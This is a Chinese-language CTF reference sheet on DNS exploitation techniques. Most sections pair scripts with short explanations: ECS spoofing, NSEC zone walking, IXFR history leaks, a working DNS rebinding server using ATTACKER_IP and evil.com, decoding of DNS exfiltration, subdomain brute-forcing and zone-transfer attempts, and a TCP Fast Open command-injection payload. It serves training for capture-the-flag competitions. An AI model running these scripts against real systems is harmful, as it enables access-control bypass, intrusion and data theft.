# CTF Misc - DNS 利用技术

## 目录
- [EDNS Client Subnet（ECS）欺骗](#edns-client-subnet-ecs-spoofing)
- [DNSSEC NSEC 遍历](#dnssec-nsec-walking)
- [增量区域传送（IXFR）](#incremental-zone-transfer-ixfr)
- [DNS 重绑定](#dns-rebinding)
- [DNS 隧道 / 外带数据](#dns-tunneling--exfiltration)
- [DNS 枚举快速参考](#dns-enumeration-quick-reference)
- [DNS 轮询 A 记录枚举（EKOPARTY 2017）](#dns-round-robin-a-record-enumeration-ekoparty-2017)
- [DNS 迷宫遍历（hxp CTF 2017）](#dns-maze-traversal-hxp-ctf-2017)
- [TCP Fast Open SYN-Payload 命令注入（Insomnihack 2019）](#tcp-fast-open-syn-payload-command-injection-insomnihack-2019)

---

## EDNS Client Subnet（ECS）欺骗
**模式（DragoNflieS, Nullcon 2026）：** DNS 服务器根据客户端 IP 返回不同的记录。使用 ECS 选项伪造来源。

```bash
# dig with ECS option
dig @52.59.124.14 -p 5053 flag.example.com TXT +subnet=10.13.37.1/24
```

```python
import dns.edns, dns.query, dns.message

q = dns.message.make_query("flag.example.com", "TXT", use_edns=True)
ecs = dns.edns.ECSOption("10.13.37.1", 24, 0)  # Internal network subnet
q.use_edns(0, 0, 8192, options=[ecs])
r = dns.query.udp(q, "target_ip", port=5053, timeout=1.5)
for rrset in r.answer:
    for rd in rrset:
        print(b"".join(rd.strings).decode())
```

**关键洞察：** 尝试 leet-speak 子网如 `10.13.37.0/24`（1337）、常见内网范围（`10.0.0.0/8`、`172.16.0.0/12`、`192.168.0.0/16`）。

## DNSSEC NSEC 遍历
**模式（DiNoS, Nullcon 2026）：** DNSSEC 区域中的 NSEC 记录通过链接到下一个名称来暴露所有域名。

```python
import subprocess, re

def walk_nsec(server, port, base_domain):
    """Walk NSEC chain to enumerate entire zone."""
    current = base_domain
    visited = set()
    records = []
    while current not in visited:
        visited.add(current)
        out = subprocess.check_output(
            ["dig", f"@{server}", "-p", str(port), "ANY", current, "+dnssec"],
            text=True)
        # Extract TXT records
        for m in re.finditer(r'TXT\s+"([^"]*)"', out):
            records.append((current, m.group(1)))
        # Follow NSEC chain
        m = re.search(r'NSEC\s+(\S+)', out)
        if m:
            current = m.group(1).rstrip('.')
        else:
            break
    return records
```

## 增量区域传送（IXFR）
**模式（Zoney, Nullcon 2026）：** 当 AXFR 被阻止时，从旧 serial 发起的 IXFR 会暴露区域更新历史，包括已删除的记录。

```bash
# AXFR blocked? Try IXFR from serial 0
dig @server -p 5054 flag.example.com IXFR=0
# Look for historical TXT records in the diff output
```

**IXFR 输出格式：** diff 显示成对出现的 SOA 记录，用于界定新增/删除。旧 SOA 与新 SOA 之间的记录是被删除的；新 SOA 之后的记录是新增的。被删除的 TXT 记录常包含 flag 片段。

---

## DNS 重绑定

**模式：** 通过让一个 DNS 名称随时间解析到不同 IP，绕过同源或基于 IP 的访问控制。

**工作原理：**
1. 攻击者控制 `evil.com` 的 DNS，TTL 极低（例如 1 秒）
2. 第一次解析：`evil.com` -> 攻击者 IP（提供恶意 JS）
3. 第二次解析：`evil.com` -> `127.0.0.1`（或内部 IP）
4. 浏览器的同源策略允许 `evil.com` 上的 JS 访问新 IP

```python
# Simple DNS rebinding server (Python + dnslib)
from dnslib import DNSRecord, RR, A
from dnslib.server import DNSServer, BaseResolver

class RebindResolver(BaseResolver):
    def __init__(self):
        self.count = {}

    def resolve(self, request, handler):
        qname = str(request.q.qname)
        self.count[qname] = self.count.get(qname, 0) + 1
        reply = request.reply()

        if self.count[qname] % 2 == 1:
            reply.add_answer(RR(qname, rdata=A("ATTACKER_IP"), ttl=1))
        else:
            reply.add_answer(RR(qname, rdata=A("127.0.0.1"), ttl=1))
        return reply
```

**工具：** [rbndr.us](http://rbndr.us/) 用于无需自定义 DNS 的快速重绑定，[singularity](https://github.com/nccgroup/singularity) 用于自动化攻击。

---

## DNS 隧道 / 外带数据

**模式：** 通过 DNS 查询（子域）或响应（TXT 记录）外带数据。

**在 PCAP 中检测：**
```bash
# Extract DNS queries from pcap
tshark -r capture.pcap -Y "dns.qry.type == 1" \
    -T fields -e dns.qry.name | sort -u

# Look for encoded subdomains (hex, base32, base64url)
tshark -r capture.pcap -Y "dns.qry.name contains '.evil.com'" \
    -T fields -e dns.qry.name
```

**解码外带数据：**
```python
import base64

# Subdomain-based exfil: data.chunk1.evil.com, data.chunk2.evil.com
queries = [...]  # extracted DNS query names
chunks = [q.split('.')[0] for q in queries if q.endswith('.evil.com')]
decoded = base64.b32decode(''.join(chunks).upper() + '====')
print(decoded)
```

**PCAP 中基于 DNS 的 C2：**
```bash
tshark -r capture.pcap -Y "dns.qry.type == 16" \
    -T fields -e dns.qry.name -e dns.txt
```

---

## DNS 轮询 A 记录枚举（EKOPARTY 2017）

**模式：** 域名配置了许多轮换的 A 记录，指向不同的后端 IP。只有部分记录提供相关的 HTTP 内容。反复查询以收集所有 IP，然后扫描并直接发起虚拟主机请求。

```bash
# Get all A records (query multiple times for round-robin)
for i in $(seq 1 100); do dig +short target.com A; done | sort -u > ips.txt

# Scan each IP for open port 80 and request with correct Host header
while read ip; do
    response=$(curl -s -m 3 -H "Host: target.com" "http://$ip/")
    if echo "$response" | grep -q "flag"; then
        echo "Found on $ip"
        echo "$response"
    fi
done < ips.txt
```

**关键洞察：** 具有异构后端的 DNS 轮询可以把内容隐藏在众多 IP 之后。单次 DNS 查询可能不会返回所有记录 — 反复查询（50-100 次）并去重以穷尽记录集。然后对每个 IP 发起直接的虚拟主机请求（`-H "Host: target.com"`）以实现完整覆盖。

---

## DNS 迷宫遍历（hxp CTF 2017）

用 DNS 记录编码的迷宫：每个 UUID 子域是一个位置，`dig -t txt` 给出提示，方向性子域的 CNAME 记录给出相邻位置：

```python
import dns.resolver
def get_neighbors(uuid, domain):
    neighbors = {}
    for direction in ['up', 'down', 'left', 'right']:
        try:
            answer = dns.resolver.resolve(f'{direction}.{uuid}.{domain}', 'CNAME')
            neighbors[direction] = str(answer[0]).split('.')[0]
        except: pass
    return neighbors

# BFS to find exit
from collections import deque
queue = deque([(start_uuid, [start_uuid])])
visited = {start_uuid}
while queue:
    current, path = queue.popleft()
    txt = dns.resolver.resolve(f'{current}.{domain}', 'TXT')
    if 'flag' in str(txt[0]):
        print(f"Found flag at {current}: {txt[0]}")
        break
    for direction, next_uuid in get_neighbors(current, domain).items():
        if next_uuid not in visited:
            visited.add(next_uuid)
            queue.append((next_uuid, path + [next_uuid]))
```

**关键洞察：** DNS 记录可以编码任意图结构。每个节点是一个子域（UUID），边是方向性子域（up/down/left/right.UUID.domain）上的 CNAME 记录，节点数据位于 TXT 记录中。标准图搜索（BFS/DFS）即可解决。积极缓存 — DNS 往返时间主导运行时间。为性能考虑，使用 `dns.resolver`（dnspython）而不是子进程 `dig` 调用。

---

## DNS 枚举快速参考

```bash
# Standard zone transfer attempt
dig @ns.target.com target.com AXFR

# Brute-force subdomains
for sub in $(cat wordlist.txt); do
    dig +short "$sub.target.com" && echo "$sub"
done

# Reverse DNS sweep
for i in $(seq 1 254); do
    dig +short -x 10.0.0.$i
done

# Check for wildcard DNS
dig randomnonexistent.target.com
```

---

## TCP Fast Open SYN-Payload 命令注入（Insomnihack 2019）

**模式：** 某服务使用 TCP Fast Open（RFC 7413），并在三次握手完成之前处理 *初始 SYN 包中携带的最多约 1460 字节数据*。如果处理器把这些字节传给命令解释器，你无需建立完整连接即可调用命令 — 对标准 TCP 扫描看起来关闭/被过滤的端口，仅对 SYN+data 有响应。该技术的常见 CTF 提示是任何提及 "RFC 741x"、"fast open" 或 "knock with data" 的地方。

```python
# Linux kernel: enable client-side TFO: sysctl -w net.ipv4.tcp_fastopen=5
# Python sockets support TFO via MSG_FASTOPEN on the first sendto().
import socket
MSG_FASTOPEN = 0x20000000

def tfo_send(host, port, payload: bytes, timeout=3.0):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    s.sendto(payload, MSG_FASTOPEN, (host, port))
    try:
        return s.recv(65536)
    finally:
        s.close()

# Scapy variant: raw SYN with payload (no kernel TFO cookie needed for testing)
# from scapy.all import IP, TCP, send
# send(IP(dst=host)/TCP(dport=port, flags='S', seq=1)/b'SyN ls -la')

print(tfo_send('10.13.37.99', 3737, b'SyN cat ./secret/me/not/flag.txt'))
```

**关键洞察：** 经典端口扫描（`nmap -sS`、`nc -vz`）不携带 SYN 数据，因此仅支持 TFO 的服务看起来没有响应。当挑战提示 RFC 7413 或 "knock with data" 时，将 payload 发送到 SYN *内部*（通过 `MSG_FASTOPEN` 或构造的 Scapy 包），并观察响应。前缀（此处为 "SyN"）通常是服务的认证 token，因为在任何嗅探到的 SYN 的前 3-4 个字节中都可见。

**参考资料：** Insomnihack 2019 — Net1，writeups 13988、13989、13990
